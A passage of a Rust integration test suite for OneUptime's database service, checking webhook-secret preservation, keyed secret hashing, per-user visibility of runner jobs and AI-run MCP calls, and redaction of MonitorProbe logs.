    // workflow keeps the one that is saved (#17267). On its own it leaves nothing to save.
    for none in [Value::Null, json!(""), json!("  ")] {
        let renamed = json!({ "name": "Incident Flow", "webhookSigningSecret": none });
        let update = UpdateBy::by_id(wf_id, row(renamed), owner.clone());
        assert_eq!(h.service.update_by(tbl, update).await?, 1);
        let alone = row(json!({ "webhookSigningSecret": none }));
        let refused = h
            .service
            .update_by(tbl, UpdateBy::by_id(wf_id, alone, owner.clone()))
            .await;
        assert!(
            matches!(&refused, Err(DbError::BadData(problem)) if problem
                == "Paste the endpoint's signing secret from Huntress to save it."),
            "{none}: {refused:?}"
        );
    }
    let kept: (String, bool, bool) = sqlx::query_as(
        r#"SELECT "name", "isWebhookSigningSecretSet", "webhookSigningSecret" IS NOT NULL
           FROM "Workflow" WHERE _id = $1"#,
    )
    .bind(wf_id)
    .fetch_one(&pool)
    .await?;
    assert_eq!(kept, ("Incident Flow".to_string(), true, true));

    // Stale optimistic misc_data_props.graphRevision -> 409 Conflict
    let mut stale_upd = UpdateBy::by_id(
        wf_id,
        row(json!({ "graph": { "nodes": [], "edges": [] } })),
        owner.clone(),
    );
    stale_upd
        .misc_data_props
        .insert("graphRevision".to_string(), json!(5));
    let conflict = h.service.update_by(tbl, stale_upd).await;
    assert!(matches!(conflict, Err(DbError::Conflict(_))));

    // Matching optimistic graphRevision=0 -> succeeds and bumps graphRevision to 1 + updates triggerId
    let graph_v2 = json!({
        "nodes": [
            {
                "id": "n2",
                "data": {
                    "componentType": "Trigger",
                    "nodeType": "Node",
                    "metadataId": "schedule",
                    "arguments": { "cron": "*/5 * * * *" }
                }
            }
        ],
        "edges": []
    });
    let mut good_upd = UpdateBy::by_id(wf_id, row(json!({ "graph": graph_v2 })), owner.clone());
    good_upd
        .misc_data_props
        .insert("graphRevision".to_string(), json!(0));
    assert_eq!(h.service.update_by(tbl, good_upd).await?, 1);

    let (new_rev, new_trigger): (i32, Option<String>) =
        sqlx::query_as("SELECT \"graphRevision\", \"triggerId\" FROM \"Workflow\" WHERE _id = $1")
            .bind(wf_id)
            .fetch_one(&pool)
            .await?;
    assert_eq!(new_rev, 1);
    assert_eq!(new_trigger.as_deref(), Some("schedule"));

    // Lowering runAs back to Default clears runAsGivenByUserId
    h.service
        .update_by(
            tbl,
            UpdateBy::by_id(wf_id, row(json!({ "runAs": "Default" })), owner),
        )
        .await?;
    let (cleared_giver,): (Option<Uuid>,) =
        sqlx::query_as("SELECT \"runAsGivenByUserId\" FROM \"Workflow\" WHERE _id = $1")
            .bind(wf_id)
            .fetch_one(&pool)
            .await?;
    assert_eq!(cleared_giver, None);

    // Keyed lookup hash: PgService::protect_write_columns writes legacy_hash_bare
    // using encryption_secret (not unkeyed SHA-256) on create and secret rotation.
    let enc_secret = "test-workflow-encryption-secret";
    let mut keyed_hooks = PgHookRegistry::new();
    register_model_hooks(
        &mut keyed_hooks,
        &ModelHookDeps::new()
            .with_postgres(pool.clone())
            .with_cache(Arc::clone(&h.cache)),
    )?;
    let keyed_service = PgService::new(
        Arc::new(SqlxPgExecutor::new(pool.clone(), None)),
        PgServiceConfig {
            hooks: keyed_hooks,
            encryption_secret: enc_secret.to_string(),
            ..PgServiceConfig::default()
        },
    );
    let root = InteractionProps::root();
    let initial_key = Uuid::new_v4().to_string();
    let keyed_wf = keyed_service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "Keyed Hash Flow",
                "webhookSecretKey": initial_key,
            })),
            &root,
            vec![],
        )
        .await?;
    let keyed_wf_id = Uuid::parse_str(
        keyed_wf
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing keyed wf _id")?,
    )?;
    let (stored_create_hash,): (Option<String>,) =
        sqlx::query_as("SELECT \"webhookSecretKeyHash\" FROM \"Workflow\" WHERE _id = $1")
            .bind(keyed_wf_id)
            .fetch_one(&pool)
            .await?;
    assert_eq!(
        stored_create_hash.as_deref(),
        Some(legacy_hash_bare(&initial_key, enc_secret).as_str())
    );
    assert_ne!(
        stored_create_hash.as_deref(),
        Some(sha256_hex(&initial_key).as_str())
    );

    let rotated_key = Uuid::new_v4().to_string();
    keyed_service
        .update_by(
            tbl,
            UpdateBy::by_id(
                keyed_wf_id,
                row(json!({ "webhookSecretKey": rotated_key })),
                root,
            ),
        )
        .await?;
    let (stored_rotated_hash,): (Option<String>,) =
        sqlx::query_as("SELECT \"webhookSecretKeyHash\" FROM \"Workflow\" WHERE _id = $1")
            .bind(keyed_wf_id)
            .fetch_one(&pool)
            .await?;
    assert_eq!(
        stored_rotated_hash.as_deref(),
        Some(legacy_hash_bare(&rotated_key, enc_secret).as_str())
    );
    assert_ne!(
        stored_rotated_hash.as_deref(),
        Some(sha256_hex(&rotated_key).as_str())
    );

    Ok(())
}

// ---------------------------------------------------------------------------
// 5 & 6. RunbookExecution & RunnerJob (privacy + AI Chat + Valkey hints)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn runbook_execution_and_runner_job_privacy_and_pending_hints() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let root = InteractionProps::root();
    let rb_exec_tbl = table("RunbookExecution")?;
    let job_tbl = table("RunnerJob")?;

    // Seed IncidentState, IncidentSeverity, a private Incident (owned by user_id), a Runbook,
    // a RunbookExecution linked to the private Incident, and an AI Chat AIRun owned by other_user_id.
    let inc_state_id = Uuid::new_v4();
    let inc_sev_id = Uuid::new_v4();
    let priv_inc_id = Uuid::new_v4();
    let runbook_id = Uuid::new_v4();
    let ai_run_id = Uuid::new_v4();
    let target_agent_id = Uuid::new_v4();

    sqlx::query(
        "INSERT INTO \"IncidentState\" (_id, version, \"projectId\", name, slug, color, \"order\", \"isCreatedState\") \
         VALUES ($1, 1, $2, 'Created', 'created', '#ff0000', 1, true)",
    )
    .bind(inc_state_id)
    .bind(h.project_id)
    .execute(&pool)
    .await?;

    sqlx::query(
        "INSERT INTO \"IncidentSeverity\" (_id, version, \"projectId\", name, slug, color, \"order\") \
         VALUES ($1, 1, $2, 'SEV1', 'sev1', '#ff0000', 1)",
    )
    .bind(inc_sev_id)
    .bind(h.project_id)
    .execute(&pool)
    .await?;

    sqlx::query(
        "INSERT INTO \"Incident\" (_id, version, \"projectId\", title, slug, \"currentIncidentStateId\", \"incidentSeverityId\", \"isPrivate\") \
         VALUES ($1, 1, $2, 'Secret Breach', 'secret-breach', $3, $4, true)",
    )
    .bind(priv_inc_id)
    .bind(h.project_id)
    .bind(inc_state_id)
    .bind(inc_sev_id)
    .execute(&pool)
    .await?;

    sqlx::query(
        "INSERT INTO \"IncidentOwnerUser\" (_id, version, \"projectId\", \"incidentId\", \"userId\") \
         VALUES ($1, 1, $2, $3, $4)",
    )
    .bind(Uuid::new_v4())
    .bind(h.project_id)
    .bind(priv_inc_id)
    .bind(h.user_id)
    .execute(&pool)
    .await?;

    sqlx::query(
        "INSERT INTO \"Runbook\" (_id, version, \"projectId\", name, slug) VALUES ($1, 1, $2, 'Restart', 'restart')",
    )
    .bind(runbook_id)
    .bind(h.project_id)
    .execute(&pool)
    .await?;

    sqlx::query(
        "INSERT INTO \"Runner\" (_id, version, \"projectId\", name, slug, key) \
         VALUES ($1, 1, $2, 'Target Runner', 'target-runner', $3)",
    )
    .bind(target_agent_id)
    .bind(h.project_id)
    .bind(Uuid::new_v4().to_string())
    .execute(&pool)
    .await?;

    sqlx::query(
        "INSERT INTO \"AIRun\" (_id, version, \"projectId\", \"runType\", status, \"userId\") \
         VALUES ($1, 1, $2, 'Chat', 'Running', $3)",
    )
    .bind(ai_run_id)
    .bind(h.project_id)
    .bind(h.other_user_id)
    .execute(&pool)
    .await?;

    // Create RunbookExecution & transition it into terminal status ("Completed")
    let exec_created = h
        .service
        .create(
            rb_exec_tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "runbookId": runbook_id.to_string(),
                "runbookNameSnapshot": "Restart",
                "status": "Running",
                "incidentId": priv_inc_id.to_string()
            })),
            &root,
            vec![],
        )
        .await?;
    let exec_id = Uuid::parse_str(
        exec_created
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing exec _id")?,
    )?;
    assert_eq!(
        h.service
            .update_by(
                rb_exec_tbl,
                UpdateBy::by_id(exec_id, row(json!({ "status": "Completed" })), root.clone())
            )
            .await?,
        1
    );

    // Create 3 RunnerJobs:
    //  - job_priv: linked to exec_id (private incident owned by user_id) + targetAgentId
    //  - job_chat: linked to ai_run_id (Chat owned by other_user_id) + runsOnGlobalRunner
    //  - job_pub: unlinked public job
    let job_priv = h
        .service
        .create(
            job_tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "runbookExecutionId": exec_id.to_string(),
                "stepId": "step-1",
                "status": "Pending",
                "script": "echo hi",
                "timeoutInMs": 30000,
                "claimDeadlineAt": "2030-01-01T00:00:00Z",
                "stepType": "Shell",
                "targetAgentId": target_agent_id.to_string()
            })),
            &root,
            vec![],
        )
        .await?;
    let job_priv_id = job_priv
        .record
        .get("_id")
        .and_then(Value::as_str)
        .ok_or("missing job_priv _id")?
        .to_string();

    // Verify Valkey pending hint published for targetAgentId
    let runner_seq_key = format!("runner:enq-seq:runner:{target_agent_id}");
    assert!(h.cache.get(&runner_seq_key).await?.is_some());
    let _ = h.cache.delete(&runner_seq_key).await;

    let job_chat = h
        .service
        .create(
            job_tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "aiRunId": ai_run_id.to_string(),
                "stepId": "step-chat",
                "status": "Pending",
                "script": "kubectl get pods",
                "timeoutInMs": 30000,
                "claimDeadlineAt": "2030-01-01T00:00:00Z",
                "stepType": "Shell",
                "runsOnGlobalRunner": true
            })),
            &root,
            vec![],
        )
        .await?;
    let job_chat_id = job_chat
        .record
        .get("_id")
        .and_then(Value::as_str)
        .ok_or("missing job_chat _id")?
        .to_string();
    assert!(h.cache.get("runner:enq-seq:global").await?.is_some());

    let job_pub = h
        .service
        .create(
            job_tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "stepId": "step-pub",
                "status": "Pending",
                "script": "echo ok",
                "timeoutInMs": 30000,
                "claimDeadlineAt": "2030-01-01T00:00:00Z",
                "stepType": "Shell"
            })),
            &root,
            vec![],
        )
        .await?;
    let job_pub_id = job_pub
        .record
        .get("_id")
        .and_then(Value::as_str)
        .ok_or("missing job_pub _id")?
        .to_string();

    // user_id (private incident owner, NOT owner of Bob's AI Chat run) sees job_priv + job_pub, NOT job_chat!
    let alice_member = member_props(&h, h.user_id, &["ReadRunnerJob", "ReadRunbookExecution"]);
    let alice_jobs = h
        .service
        .find_by(
            job_tbl,
            row(json!({ "projectId": h.project_id.to_string() })),
            Some(&row(json!({ "_id": true }))),
            None,
            0,
            50,
            &alice_member,
            false,
        )
        .await?;
    let alice_ids: Vec<&str> = alice_jobs
        .rows
        .iter()
        .filter_map(|r| r.get("_id").and_then(Value::as_str))
        .collect();
    assert!(alice_ids.contains(&job_priv_id.as_str()));
    assert!(alice_ids.contains(&job_pub_id.as_str()));
    assert!(!alice_ids.contains(&job_chat_id.as_str()));
    assert_eq!(
        h.service
            .count_by(
                job_tbl,
                row(json!({ "projectId": h.project_id.to_string() })),
                None,
                &alice_member,
                false
            )
            .await?
            .count,
        2
    );

    // other_user_id (Bob: owner of AI Chat run, NOT owner of private incident) sees job_chat + job_pub, NOT job_priv!
    let bob_member = member_props(
        &h,
        h.other_user_id,
        &["ReadRunnerJob", "ReadRunbookExecution"],
    );
    let bob_jobs = h
        .service
        .find_by(
            job_tbl,
            row(json!({ "projectId": h.project_id.to_string() })),
            Some(&row(json!({ "_id": true }))),
            None,
            0,
            50,
            &bob_member,
            false,
        )
        .await?;
    let bob_ids: Vec<&str> = bob_jobs
        .rows
        .iter()
        .filter_map(|r| r.get("_id").and_then(Value::as_str))
        .collect();
    assert!(bob_ids.contains(&job_chat_id.as_str()));
    assert!(bob_ids.contains(&job_pub_id.as_str()));
    assert!(!bob_ids.contains(&job_priv_id.as_str()));

    // Master admin sees all 3
    let admin = InteractionProps::master_admin(Some(h.user_id.to_string()));
    assert_eq!(
        h.service
            .count_by(
                job_tbl,
                row(json!({ "projectId": h.project_id.to_string() })),
                None,
                &admin,
                false
            )
            .await?
            .count,
        3
    );

    // Every job of the project is judged, however many it has (Node filters in the query): a job
    // of the private run made after ten thousand others is still Alice's to read, not Bob's.
    sqlx::query(
        r#"INSERT INTO "RunnerJob"
             ("_id", "version", "projectId", "stepId", "status", "script", "timeoutInMs",
              "claimDeadlineAt", "stepType")
           SELECT gen_random_uuid(), 1, $1, 'step-earlier', 'Succeeded', 'echo ok', 30000, now(),
                  'Shell'
           FROM generate_series(1, 10000)"#,
    )
    .bind(h.project_id)
    .execute(&pool)
    .await?;
    let late = h
        .service
        .create(
            job_tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "runbookExecutionId": exec_id.to_string(),
                "stepId": "step-late",
                "status": "Pending",
                "script": "echo late",
                "timeoutInMs": 30000,
                "claimDeadlineAt": "2030-01-01T00:00:00Z",
                "stepType": "Shell"
            })),
            &root,
            vec![],
        )
        .await?;
    let late_id = late
        .record
        .get("_id")
        .and_then(Value::as_str)
        .ok_or("missing late job _id")?
        .to_string();
    let the_late_job = row(json!({ "projectId": h.project_id.to_string(), "_id": late_id }));
    for (reader, sees) in [(&alice_member, 1), (&bob_member, 0)] {
        let read = h
            .service
            .find_by(
                job_tbl,
                the_late_job.clone(),
                Some(&row(json!({ "_id": true }))),
                None,
                0,
                50,
                reader,
                false,
            )
            .await?;
        assert_eq!(read.rows.len(), sees);
        let counted = h
            .service
            .count_by(job_tbl, the_late_job.clone(), None, reader, false)
            .await?;
        assert_eq!(counted.count, sees as u64);
    }

    // A job its reader may not see is found by no way of writing its ID, nor once the run, the
    // private incident or the chat it belongs to is deleted. A chat's job is its own person's: a
    // Project Owner, who reads the private incident's, does not read it either.
    let found = async |reader: &InteractionProps, id: Value| -> Result<(usize, u64), DbError> {
        let job = row(json!({ "projectId": h.project_id.to_string(), "_id": id }));
        let select = row(json!({ "_id": true }));
        let read = h
            .service
            .find_by(
                job_tbl,
                job.clone(),
                Some(&select),
                None,
                0,
                50,
                reader,
                false,
            )
            .await?;
        let counted = h.service.count_by(job_tbl, job, None, reader, false);
        Ok((read.rows.len(), counted.await?.count))
    };
    let owner = owner_props(&h);
    let hidden = [
        (&bob_member, &job_priv_id),
        (&alice_member, &job_chat_id),
        (&owner, &job_chat_id),
    ];
    let shown = [
        (&alice_member, &job_priv_id),
        (&bob_member, &job_chat_id),
        (&owner, &job_priv_id),
    ];
    for (jobs, finds) in [(hidden, (0, 0)), (shown, (1, 1))] {
        for (reader, id) in jobs {
            let uuid = Uuid::parse_str(id)?;
            let object = json!({ "_type": "ObjectID", "value": id });
            for written in [
                json!(uuid.simple().to_string()),
                json!(uuid.braced().to_string()),
                json!(uuid.urn().to_string()),
                json!(format!(" {} ", id.to_uppercase())),
                object.clone(),
                json!({ "_type": "Includes", "value": [object] }),
                json!({ "_type": "Includes", "value": [uuid.simple().to_string()] }),
            ] {
                assert_eq!(found(reader, written.clone()).await?, finds, "{written}");
            }
        }
    }
    for (table, id) in [
        ("Incident", priv_inc_id),
        ("RunbookExecution", exec_id),
        ("AIRun", ai_run_id),
    ] {
        let delete = format!(r#"UPDATE "{table}" SET "deletedAt" = now() WHERE "_id" = $1"#);
        sqlx::query(sqlx::AssertSqlSafe(delete))
            .bind(id)
            .execute(&pool)
            .await?;
        for (reader, id) in hidden {
            assert_eq!(found(reader, json!(id)).await?, (0, 0), "{table} deleted");
        }
    }

    Ok(())
}

/// A call of an MCP server that OneUptime AI sends through a Runner holds what was asked and what
/// was answered. It is read by those who read the AI run it was made for: one of a security case's
/// run by a server admin alone, and one that names no run by nobody but OneUptime.
#[tokio::test]
async fn a_call_of_an_mcp_server_through_a_runner_is_read_by_those_who_read_its_ai_run(
) -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let state: Uuid = sqlx::query_scalar(
        r##"INSERT INTO "IncidentState" (version, "projectId", name, slug, color, "order", "isCreatedState")
            VALUES (1, $1, 'Created', 'created', '#ff0000', 1, TRUE) RETURNING "_id""##,
    )
    .bind(h.project_id)
    .fetch_one(&pool)
    .await?;
    let severity: Uuid = sqlx::query_scalar(
        r##"INSERT INTO "IncidentSeverity" (version, "projectId", name, slug, color, "order")
            VALUES (1, $1, 'SEV1', 'sev1', '#ff0000', 1) RETURNING "_id""##,
    )
    .bind(h.project_id)
    .fetch_one(&pool)
    .await?;
    // A private incident, whose owner is Alice, and one that everybody reads.
    let mut incidents = Vec::new();
    for is_private in [true, false] {
        let incident: Uuid = sqlx::query_scalar(
            r#"INSERT INTO "Incident" (version, "projectId", title, slug, "currentIncidentStateId",
                   "incidentSeverityId", "isPrivate")
               VALUES (1, $1, 'Breach', gen_random_uuid()::text, $2, $3, $4) RETURNING "_id""#,
        )
        .bind(h.project_id)
        .bind(state)
        .bind(severity)
        .bind(is_private)
        .fetch_one(&pool)
        .await?;
        incidents.push(incident);
    }
    sqlx::query(
        r#"INSERT INTO "IncidentOwnerUser" (version, "projectId", "incidentId", "userId")
           VALUES (1, $1, $2, $3)"#,
    )
    .bind(h.project_id)
    .bind(incidents[0])
    .bind(h.user_id)
    .execute(&pool)
    .await?;

    // A call of Bob's chat, one of the investigation of each incident, one of each run OneUptime
    // starts for a security case, and one of no run.
    let bob = Some(h.other_user_id);
    let case = Some(Uuid::new_v4());
    let (private, public) = (Some(incidents[0]), Some(incidents[1]));
    for (call, run) in [
        ("chat", Some(("Chat", bob, None, None))),
        ("private", Some(("Investigation", None, private, None))),
        ("public", Some(("Investigation", None, public, None))),
        ("response", Some(("SecurityCaseResponse", None, None, case))),
        ("triage", Some(("Investigation", None, None, case))),
        ("unnamed", None),
    ] {
        let run: Option<Uuid> = match run {
            None => None,
            Some((run_type, asker, incident, security_case)) => Some(
                sqlx::query_scalar(
                    r#"INSERT INTO "AIRun" (version, "projectId", "runType", status, "userId",
                           "triggeredByIncidentId", "triggeredBySecurityCaseId")
                       VALUES (1, $1, $2, 'Completed', $3, $4, $5) RETURNING "_id""#,
                )
                .bind(h.project_id)
                .bind(run_type)
                .bind(asker)
                .bind(incident)
                .bind(security_case)
                .fetch_one(&pool)
                .await?,
            ),
        };
        sqlx::query(
            r#"INSERT INTO "RunnerJob" (version, "projectId", "aiRunId", origin, "stepId",
                   "stepType", status, script, output, "timeoutInMs", "claimDeadlineAt")
               VALUES (1, $1, $2, 'Runbook', $3, 'McpProxy', 'Succeeded', '', 'logs', 30000,
                   now())"#,
        )
        .bind(h.project_id)
        .bind(run)
        .bind(call)
        .execute(&pool)
        .await?;
    }

    let reads = ["ReadRunbookExecution"];
    let readers: [(InteractionProps, &[&str]); 5] = [
        (member_props(&h, h.user_id, &reads), &["private", "public"]),
        (
            member_props(&h, h.other_user_id, &reads),
            &["chat", "public"],
        ),
        (owner_props(&h), &["private", "public"]),
        (
            InteractionProps::master_admin(Some(h.user_id.to_string())),
            &["chat", "private", "public", "response", "triage"],
        ),
        (
            InteractionProps::root(),
            &["chat", "private", "public", "response", "triage", "unnamed"],
        ),
    ];
    let jobs = table("RunnerJob")?;
    let of_the_project = row(json!({ "projectId": h.project_id.to_string() }));
    for (reader, calls) in readers {
        let read = h
            .service
            .find_by(
                jobs,
                of_the_project.clone(),
                Some(&row(json!({ "stepId": true }))),
                None,
                0,
                50,
                &reader,
                false,
            )
            .await?;
        let mut told: Vec<&str> = read
            .rows
            .iter()
            .filter_map(|job| job.get("stepId").and_then(Value::as_str))
            .collect();
        told.sort_unstable();
        assert_eq!(told, calls, "{reader:?}");
        let counted = h
            .service
            .count_by(jobs, of_the_project.clone(), None, &reader, false)
            .await?;
        assert_eq!(counted.count, calls.len() as u64, "{reader:?}");
    }
    Ok(())
}

/// Whoever may start a runbook is told how it is done when they create a run as a record. What
/// OneUptime starts is written.
#[tokio::test]
async fn a_run_created_as_a_record_is_answered_with_how_a_runbook_is_started() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let runs = table("RunbookExecution")?;
    let runbook_id = Uuid::new_v4();
    sqlx::query(
        r#"INSERT INTO "Runbook" (_id, version, "projectId", name, slug) VALUES ($1, 1, $2, 'Restart', 'restart')"#,
    )
    .bind(runbook_id)
    .bind(h.project_id)
    .execute(&pool)
    .await?;
    let mut run = row(json!({
        "projectId": h.project_id.to_string(),
        "runbookId": runbook_id.to_string(),
        "runbookNameSnapshot": "Restart",
        "stepExecutions": [],
    }));

    for caller in [owner_props(&h), member_props(&h, h.other_user_id, &[])] {
        let refused = h.service.create(runs, run.clone(), &caller, vec![]).await;
        assert!(
            matches!(&refused, Err(DbError::BadData(why)) if why == RUN_STARTS_WITH_ITS_RUNBOOK_MESSAGE),
            "{refused:?}"
        );
    }
    let written = r#"SELECT count(*) FROM "RunbookExecution" WHERE "runbookId" = $1"#;
    let count: i64 = sqlx::query_scalar(written)
        .bind(runbook_id)
        .fetch_one(&pool)
        .await?;
    assert_eq!(count, 0);

    run.insert("status".to_string(), json!("Scheduled"));
    h.service
        .create(runs, run, &InteractionProps::root(), vec![])
        .await?;
    let count: i64 = sqlx::query_scalar(written)
        .bind(runbook_id)
        .fetch_one(&pool)
        .await?;
    assert_eq!(count, 1);
    Ok(())
}

// ---------------------------------------------------------------------------
// 7. MonitorProbe
// ---------------------------------------------------------------------------

#[tokio::test]
async fn monitor_probe_probable_duplicate_reset_redaction_and_hints() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("MonitorProbe")?;
    let root = InteractionProps::root();
    let owner = owner_props(&h);

    let status_id = Uuid::new_v4();
    let api_mon_id = Uuid::new_v4();
    let manual_mon_id = Uuid::new_v4();
    let probe1_id = Uuid::new_v4();
    let probe2_id = Uuid::new_v4();

    sqlx::query(
        "INSERT INTO \"MonitorStatus\" (_id, version, \"projectId\", name, slug, color, priority, \"isOperationalState\") \
         VALUES ($1, 1, $2, 'Up', 'up', '#00ff00', 1, true)",
    )
    .bind(status_id)
    .bind(h.project_id)
    .execute(&pool)
    .await?;

    sqlx::query(
        "INSERT INTO \"Monitor\" (_id, version, \"projectId\", name, slug, \"monitorType\", \"currentMonitorStatusId\", \"keepResponseContent\") \
         VALUES ($1, 1, $2, 'API Mon', 'api-mon', 'API', $3, false)",
    )
    .bind(api_mon_id)
    .bind(h.project_id)
    .bind(status_id)
    .execute(&pool)
    .await?;

    sqlx::query(
        "INSERT INTO \"Monitor\" (_id, version, \"projectId\", name, slug, \"monitorType\", \"currentMonitorStatusId\") \
         VALUES ($1, 1, $2, 'Manual Mon', 'manual-mon', 'Manual', $3)",
    )
    .bind(manual_mon_id)
    .bind(h.project_id)
    .bind(status_id)
    .execute(&pool)
    .await?;

    for (pid, name, slug) in [
        (probe1_id, "US East", "us-east"),
        (probe2_id, "EU West", "eu-west"),
    ] {
        sqlx::query(
            "INSERT INTO \"Probe\" (_id, version, \"projectId\", key, name, slug, \"probeVersion\") \
             VALUES ($1, 1, $2, $3, $4, $5, '1.0.0')",
        )
        .bind(pid)
        .bind(h.project_id)
        .bind(Uuid::new_v4().to_string())
        .bind(name)
        .bind(slug)
        .execute(&pool)
        .await?;
    }

    // Non-probable monitor (Manual) rejected
    let non_prob = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "monitorId": manual_mon_id.to_string(),
                "probeId": probe1_id.to_string()
            })),
            &owner,
            vec![],
        )
        .await;
    assert!(matches!(
        non_prob,
        Err(DbError::BadData(msg)) if msg.contains("cannot be monitored by a probe")
    ));

    // Seed another feature on probe1 so we prove MonitorProbe updates the shared JSON key
    // (`probe-pending-work:<probeId>`) without clobbering sibling features or writing a dead
    // `:monitors` suffix key.
    let p1_hint_key = probe_pending_work::key_for(&probe1_id.to_string());
    let p2_hint_key = probe_pending_work::key_for(&probe2_id.to_string());
    let _ = h.cache.delete(&p1_hint_key).await;
    let _ = h.cache.delete(&p2_hint_key).await;
    let poll_started_before_create = Utc::now() - chrono::Duration::seconds(2);
    probe_pending_work::record_poll_outcome(
        h.cache.as_ref(),
        &probe1_id.to_string(),
        probe_feature::DISCOVERY_SCANS,
        false,
        poll_started_before_create,
        None,
    )
    .await;

    // Probable monitor (API) succeeds, defaults nextPingAt/lastPingAt, marks probe pending hint
    let mp = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "monitorId": api_mon_id.to_string(),
                "probeId": probe1_id.to_string()
            })),
            &owner,
            vec![],
        )
        .await?;
    let mp_id = Uuid::parse_str(
        mp.record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing mp _id")?,
    )?;
    assert!(mp.record.get("nextPingAt").is_some_and(|v| !v.is_null()));
    assert!(mp.record.get("lastPingAt").is_some_and(|v| !v.is_null()));

    let legacy_bad_p1_key = format!("{PROBE_PENDING_WORK_KEY_PREFIX}{probe1_id}:monitors");
    assert_eq!(
        h.cache.get(&legacy_bad_p1_key).await?,
        None,
        "MonitorProbe must write the shared probe-pending-work:<probeId> JSON key, not :monitors"
    );
    let p1_raw = h
        .cache
        .get(&p1_hint_key)
        .await?
        .ok_or("missing probe-pending-work:<probe1> hint after create")?;
    let p1_state = ProbePendingWork::from_json_str(&p1_raw)
        .ok_or("probe-pending-work:<probe1> must be valid ProbePendingWork JSON")?;
    assert_eq!(p1_state.flags.get(probe_feature::MONITORS), Some(&true));
    assert_eq!(
        p1_state.flags.get(probe_feature::DISCOVERY_SCANS),
        Some(&false),
        "sibling feature state must be preserved"
    );
    assert!(
        p1_state
            .marked_at_ms
            .get(probe_feature::MONITORS)
            .is_some_and(|&ms| ms > poll_started_before_create.timestamp_millis()),
        "markedAtMs.monitors must be set so concurrent empty polls cannot clear it"
    );

    // A concurrent empty monitor poll that started before the MonitorProbe create must not
    // clear the pending monitors flag (#15823).
    probe_pending_work::record_poll_outcome(
        h.cache.as_ref(),
        &probe1_id.to_string(),
        probe_feature::MONITORS,
        false,
        poll_started_before_create,
        Some(Utc::now() + chrono::Duration::minutes(5)),
    )
    .await;
    let p1_after_empty = ProbePendingWork::from_json_str(
        &h.cache
            .get(&p1_hint_key)
            .await?
            .ok_or("missing probe-pending-work:<probe1> after empty poll")?,
    )
    .ok_or("invalid ProbePendingWork JSON after empty poll")?
    .resolved();
    assert_eq!(
        p1_after_empty.flags.get(probe_feature::MONITORS),
        Some(&true),
        "empty poll started before MonitorProbe create must not clear monitors hint"
    );
    let _ = h.cache.delete(&p1_hint_key).await;

    // Duplicate (monitorId, probeId) rejected
    let dup = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "monitorId": api_mon_id.to_string(),
                "probeId": probe1_id.to_string()
            })),
            &owner,
            vec![],
        )
        .await;
    assert!(matches!(
        dup,
        Err(DbError::BadData(msg)) if msg.contains("already added")
    ));

    // Populate sensitive lastMonitoringLog directly; non-root find redacts it (keepResponseContent=false)
    sqlx::query(
        "UPDATE \"MonitorProbe\" SET \"lastMonitoringLog\" = $1::jsonb, \"lastCheckTimes\" = '{\"step1\": 123}'::jsonb WHERE _id = $2",
    )
    .bind(
        json!({
            "step-1": {
                "responseCode": 200,
                "responseBody": "TOP_SECRET_BODY",
                "requestBody": "SECRET_REQ",
                "responseHeaders": { "x-secret": "1" },
                "requestHeaders": { "authorization": "Bearer xyz" }
            }
        })
        .to_string(),
    )
    .bind(mp_id)
    .execute(&pool)
    .await?;

    let non_root_found = h
        .service
        .find_by(
            tbl,
            row(json!({ "_id": mp_id.to_string() })),
            Some(&row(json!({ "_id": true, "lastMonitoringLog": true }))),
            None,
            0,
            1,
            &owner,
            false,
        )
        .await?;
    let log_step = non_root_found
        .rows
        .first()
        .and_then(|r| r.get("lastMonitoringLog"))
        .and_then(|v| v.get("step-1"))
        .and_then(Value::as_object)
        .ok_or("missing redacted step-1")?;
    assert_eq!(log_step.get("responseCode"), Some(&json!(200)));
    assert!(!log_step.contains_key("responseBody"));
    assert!(!log_step.contains_key("requestBody"));
    assert!(!log_step.contains_key("responseHeaders"));
    assert!(!log_step.contains_key("requestHeaders"));
    assert_eq!(
        log_step.get("isResponseContentOmitted"),
        Some(&Value::Bool(true))
    );

    // Root find keeps unredacted body
    let root_found = h
        .service
        .find_by(
            tbl,
            row(json!({ "_id": mp_id.to_string() })),
            Some(&row(json!({ "_id": true, "lastMonitoringLog": true }))),
            None,
            0,
            1,
            &root,
            false,
        )
        .await?;
    assert_eq!(
        root_found
            .rows
            .first()
            .and_then(|r| r.get("lastMonitoringLog"))
            .and_then(|v| v.get("step-1"))
            .and_then(|s| s.get("responseBody"))
            .and_then(Value::as_str),
        Some("TOP_SECRET_BODY")
    );

    // Switching probeId to probe2 resets lastMonitoringLog & lastCheckTimes and marks probe2 pending
    h.service
        .update_by(
            tbl,
            UpdateBy::by_id(
                mp_id,
                row(json!({ "probeId": probe2_id.to_string() })),
                owner,
            ),
        )
        .await?;
    let (reset_log, reset_checks): (Value, Value) = sqlx::query_as(
        "SELECT \"lastMonitoringLog\", \"lastCheckTimes\" FROM \"MonitorProbe\" WHERE _id = $1",
    )
    .bind(mp_id)
    .fetch_one(&pool)
    .await?;
    assert_eq!(reset_log, json!({}));
    assert_eq!(reset_checks, json!({}));

    let p2_raw = h
        .cache
        .get(&p2_hint_key)
        .await?
        .ok_or("missing probe-pending-work:<probe2> hint after probe switch")?;
